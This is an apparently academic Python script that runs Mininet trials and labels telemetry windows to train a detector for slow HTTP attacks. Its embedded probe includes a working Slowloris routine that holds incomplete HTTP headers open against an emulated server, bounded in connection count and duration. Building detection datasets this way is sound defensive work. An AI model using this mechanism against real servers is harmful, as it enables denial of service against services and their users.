#!/usr/bin/env python3
"""Generate one labeled EECE499 Mininet HTTP trial without changing the project code.

Runs the existing topology.py telemetry integration, injects bounded connections only
from the Mininet attacker namespace, and labels complete service_A observation windows
using independently recorded monotonic timestamps. Run as root inside the test VM.
"""
import argparse
import csv
import json
import math
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import time

FEATURES = (
    'active_http_connections', 'incomplete_http_requests',
    'max_incomplete_age_seconds', 'accepted_connections_per_window',
    'completed_requests_per_window',
    'header_lines_received_per_window',
    'mean_incomplete_age_seconds',
    'std_incomplete_age_seconds',
    'mean_pending_header_lines',
    'incomplete_requests_terminated_per_window',
)

# Executed only in the emulated attacker's Linux network namespace.
PROBE = r'''
import json, socket, sys, time
mode, count_s, hold_s, interval_s = sys.argv[1:]
count = int(count_s); hold = float(hold_s); interval = float(interval_s)
sockets = []
first_send = None
keepalive_writes = 0
failed_writes = 0
benign_completed = 0
benign_failed = 0
try:
    for i in range(count):
        s = socket.create_connection(('10.10.2.10', 8000), timeout=3)
        s.settimeout(3)
        # Deliberately omit the empty line that terminates HTTP headers.
        s.sendall(b'GET / HTTP/1.1\r\nHost: 10.10.2.10\r\nX-Telemetry-Probe: pending')
        now = time.monotonic_ns()
        if first_send is None:
            first_send = now
        sockets.append(s)
    print(json.dumps({'firstPacketEmittedMonotonicNs': first_send,
                      'opened': len(sockets), 'mode': mode}), flush=True)
    deadline = time.monotonic() + hold
    if mode == 'attack':
        # Slowloris mechanism: periodically extend the unfinished header block,
        # without ever sending the final CRLF CRLF. Bounded to the testbed.
        serial = 0
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            time.sleep(min(interval, remaining))
            if time.monotonic() >= deadline:
                break
            serial += 1
            for s in sockets:
                try:
                    s.sendall(('\r\nX-Keepalive-%d: still-pending' % serial).encode('ascii'))
                    keepalive_writes += 1
                except OSError:
                    failed_writes += 1
    else:
        # Legitimate slow clients gradually send a header value,
        # then finish the request and receive a valid response.
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            time.sleep(min(2.0, remaining))
            if time.monotonic() < deadline:
                for s in sockets:
                    try:
                        s.sendall(b'\r\nAccept-Language: en')
                    except OSError:
                        benign_failed += 1
        for s in sockets:
            try:
                s.sendall(b'\r\n\r\n')
                status = s.recv(256).split(b'\r\n', 1)[0]
                if status.startswith(b'HTTP/') and b' 200 ' in status:
                    benign_completed += 1
                else:
                    benign_failed += 1
            except OSError:
                benign_failed += 1
finally:
    for s in sockets:
        try: s.close()
        except OSError: pass
    print(json.dumps({'connectionsClosedMonotonicNs': time.monotonic_ns(),
                      'closed': len(sockets), 'keepaliveWrites': keepalive_writes,
                      'failedKeepaliveWrites': failed_writes,
                       'benignCompletedRequests': benign_completed,
                       'benignFailedRequests': benign_failed}), flush=True)
'''

def read_json(path):
    return json.loads(path.read_text(encoding='utf-8'))

def append_csv(run_path, run_id, mode, onset_ns, end_ns, output):
    n = 0
    with output.open('w', newline='', encoding='utf-8') as f:
        fields = ['trial_id', 'mode', 'label', 'observation_start_ns',
                  'observation_end_ns', 'sequence_id'] + list(FEATURES)
        writer = csv.DictWriter(f, fieldnames=fields)
        writer.writeheader()
        with (run_path/'collector.jsonl').open(encoding='utf-8') as source:
            for line in source:
                r = json.loads(line)
                if r.get('kind') != 'observation' or r.get('streamId') != 'service_A':
                    continue
                a, b = r['observationStartMonotonicNs'], r['observationEndMonotonicNs']
                vals = r['values']
                if not all(k in vals for k in FEATURES):
                    raise ValueError('Missing required service_A feature')
                label = int(onset_ns is not None and a < end_ns and b > onset_ns)
                # Windows during the connection closure boundary are ambiguous, exclude
                # from training, but keep their original raw collector records.
                if end_ns is not None and a < end_ns < b:
                    continue
                row = dict(trial_id=run_id, mode=mode, label=label,
                           observation_start_ns=a, observation_end_ns=b,
                           sequence_id=r['sequenceId'])
                row.update({k: vals[k] for k in FEATURES})
                writer.writerow(row)
                n += 1
    return n

def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('--mode', required=True, choices=['normal', 'legitimate-slow', 'attack'])
    p.add_argument('--trial-id', required=True, help='Unique run name, letters/digits/_/- only')
    p.add_argument('--duration', type=int, default=60, help='Seconds, 40-300')
    p.add_argument('--probe-start', type=int, default=15, help='Seconds after run starts')
    p.add_argument('--connections', type=int, help='Number of probe connections (1-15); default depends on mode')
    p.add_argument('--hold', type=float, help='Seconds to hold incomplete requests (1-15); default depends on mode')
    p.add_argument('--header-interval', type=float, default=2.0,
                   help='Attack only: seconds between partial-header extensions (1-5)')
    p.add_argument('--without-ditto', action='store_true', help='Collector only, no Ditto publication')
    p.add_argument('--update-interval', type=float, default=1)
    p.add_argument('--delay', type=float, default=0)
    p.add_argument('--loss', type=float, default=0)
    p.add_argument('--seed', type=int, default=42)
    args = p.parse_args()
    if not (args.update_interval > 0
            and args.delay >= 0
            and 0 <= args.loss <= 1
            and all(math.isfinite(x) for x in
                    (args.update_interval, args.delay, args.loss))):
        p.error('Invalid synchronization configuration')
    if os.geteuid() != 0:
        p.error('Run with sudo -E; Mininet requires root.')
    if not re.fullmatch(r'[A-Za-z0-9_-]{1,48}', args.trial_id):
        p.error('Invalid trial ID')
    if not (40 <= args.duration <= 300 and 8 <= args.probe_start <= args.duration - 20):
        p.error('Use duration 40-300 and probe-start 8..duration-20')
    if not (math.isfinite(args.header_interval) and 1 <= args.header_interval <= 5):
        p.error('Use header-interval between 1 and 5 seconds')
    if args.mode == 'normal' and (args.connections is not None or args.hold is not None):
        p.error('--connections and --hold only apply to probe modes')
    default_count, default_hold = ((1, 3.0) if args.mode == 'legitimate-slow' else (10, 8.0))
    count = args.connections if args.connections is not None else default_count
    hold = args.hold if args.hold is not None else default_hold
    if not (1 <= count <= 15 and math.isfinite(hold) and 1 <= hold <= 15):
        p.error('Use 1-15 probe connections and hold 1-15 seconds')
    if args.mode != 'normal' and args.probe_start + hold + 5 > args.duration:
        p.error('Leave at least 5 seconds after the probe ends within the trial')
    if shutil.which('mnexec') is None:
        p.error('mnexec not found')
    root = Path(__file__).resolve().parent
    if not (root/'topology.py').exists():
        p.error('Copy this script into eece499-testbed beside topology.py')
    if not args.without_ditto and not all(os.environ.get(k) for k in ('DITTO_USERNAME','DITTO_PASSWORD','DITTO_SUBJECT')):
        p.error('Ditto credentials/subject not set; export them in this terminal or use --without-ditto')
    run_dir = root/'runs'/f'dataset-{args.trial_id}'
    if run_dir.exists():
        p.error(f'Output already exists: {run_dir}; choose a new trial-id')
    # Do not expose password in logs or arguments.
    cmd = [sys.executable, str(root/'topology.py'), '--telemetry-demo', '--duration', str(args.duration),
           '--sample-interval', '1', '--update-interval', str(args.update_interval), '--read-interval', '1',
           '--delay', str(args.delay),
           '--loss', str(args.loss), '--seed', str(args.seed), '--run-id', args.trial_id,
           '--output', str(run_dir)]
    if not args.without_ditto:
        cmd += ['--ditto']
    print('Starting', args.mode, 'trial', args.trial_id, flush=True)
    process = subprocess.Popen(cmd, cwd=root, stdout=(run_dir.parent/f'dataset-{args.trial_id}.console.log').open('w'),
                               stderr=subprocess.STDOUT)
    onset_ns = end_ns = None
    probe_result = None
    try:
        deadline = time.monotonic() + 45
        while not (run_dir/'http-status.json').exists():
            if process.poll() is not None:
                raise RuntimeError('Mininet/integration stopped during startup; see console log')
            if time.monotonic() > deadline:
                raise RuntimeError('Server startup exceeded 45s; inspect console log')
            time.sleep(.2)
        # Synchronize to runtime origin if available, not first JSON status emission.
        manifest = read_json(run_dir/'runtime-manifest.json')
        runtime_start_ns = manifest['monotonic_start_ns']
        target_ns = runtime_start_ns + args.probe_start*1_000_000_000
        while time.monotonic_ns() < target_ns:
            if process.poll() is not None:
                raise RuntimeError('Run stopped before probe')
            time.sleep(.1)
        if args.mode != 'normal':
            # Probe count/hold were validated from CLI options above.
            pid = manifest['nodes']['atk']['pid']
            q = subprocess.run(['mnexec', '-a', str(pid), sys.executable, '-c', PROBE,
                                args.mode, str(count), str(hold), str(args.header_interval)], capture_output=True,
                               text=True, timeout=hold+15)
            if q.returncode != 0:
                raise RuntimeError('Namespace probe failed: '+q.stderr[-600:])
            records = [json.loads(x) for x in q.stdout.splitlines() if x.strip()]
            onset_ns = records[0]['firstPacketEmittedMonotonicNs']
            end_ns = records[-1]['connectionsClosedMonotonicNs']
            probe_result = dict(mode=args.mode, intendedConnectionCount=count, intendedHoldSeconds=hold,
                                headerIntervalSeconds=(args.header_interval if args.mode=='attack' else None),
                                keepaliveWrites=records[-1]['keepaliveWrites'],
                                failedKeepaliveWrites=records[-1]['failedKeepaliveWrites'],
                                opened=records[0]['opened'], closed=records[-1]['closed'],
                                actualStartMonotonicNs=onset_ns, actualEndMonotonicNs=end_ns)
            if args.mode == 'legitimate-slow':
                probe_result['benignCompletedRequests'] = records[-1]['benignCompletedRequests']
                probe_result['benignFailedRequests'] = records[-1]['benignFailedRequests']
                if (probe_result['benignCompletedRequests'] != count
                        or probe_result['benignFailedRequests'] != 0):
                    raise RuntimeError('Legitimate slow HTTP requests did not all complete successfully')
            if count != probe_result['opened']:
                raise RuntimeError('Not all probe connections were opened')
            if args.mode == 'attack' and probe_result['keepaliveWrites'] < count:
                raise RuntimeError('No complete periodic-header cycle was transmitted; trial invalid')
            (run_dir/'probe-ground-truth.json').write_text(json.dumps(probe_result, indent=2)+'\n')
            print('Probe:', probe_result, flush=True)
        rc = process.wait(timeout=args.duration+35)
        if rc != 0:
            raise RuntimeError(f'Run returned {rc}; inspect console log')
        results = read_json(run_dir/'integration-results.json')
        if not args.without_ditto and not results.get('integrationPassed'):
            raise RuntimeError('Ditto integration did not pass; see integration-results.json')
        if results.get('collectionErrors') or results.get('workerErrors'):
            raise RuntimeError('Collection/worker errors; do not use this trial for training')
        if not args.without_ditto and results.get('confirmedUpdatesPerStream',{}).get('service_A',0) < 2:
            raise RuntimeError('No confirmed service_A updates')
        out = run_dir/'labeled-service-A.csv'
        samples = append_csv(run_dir, args.trial_id, args.mode,
                             onset_ns if args.mode=='attack' else None,
                             end_ns if args.mode=='attack' else None, out)
        if args.mode == 'attack':
            # Verify attack telemetry actually changed before trusting this trial.
            rows = list(csv.DictReader(out.open()))
            observed = max(float(x['incomplete_http_requests']) for x in rows) if rows else 0
            if observed < 2:
                raise RuntimeError('Attack trial did not show >=2 incomplete requests; inspect timing')
        meta = dict(trialId=args.trial_id, mode=args.mode, sampleCount=samples,
                    probeStartSeconds=args.probe_start, probeConnections=(count if args.mode != 'normal' else None),
                    probeHoldSeconds=(hold if args.mode != 'normal' else None),
                    headerIntervalSeconds=(args.header_interval if args.mode=='attack' else None),
                    trainingLabelDefinition='1 iff observation window overlaps bounded attack emission interval; legitimate-slow is benign',
                    attackGroundTruth=probe_result if args.mode=='attack' else None,
                    note='Bounded incomplete-header attack with periodic extensions only in attack mode. Labels indicate attack window, not proven denial of service. Do not feed labels or metadata to detector.')
        (run_dir/'dataset-trial.json').write_text(json.dumps(meta, indent=2)+'\n')
        results['attackGenerated'] = args.mode == 'attack'
        (run_dir/'integration-results.json').write_text(
            json.dumps(results, indent=2)+'\n')
        print('SUCCESS:', samples, 'labeled windows at', out, flush=True)
        print('Console:', run_dir.parent/f'dataset-{args.trial_id}.console.log', flush=True)
        return 0
    except Exception as exc:
        print('TRIAL FAILED:', exc, file=sys.stderr, flush=True)
        return 1
    finally:
        if process.poll() is None:
            process.terminate()
            try:
                process.wait(timeout=10)
            except subprocess.TimeoutExpired:
                process.kill(); process.wait()

if __name__=='__main__':
    raise SystemExit(main())
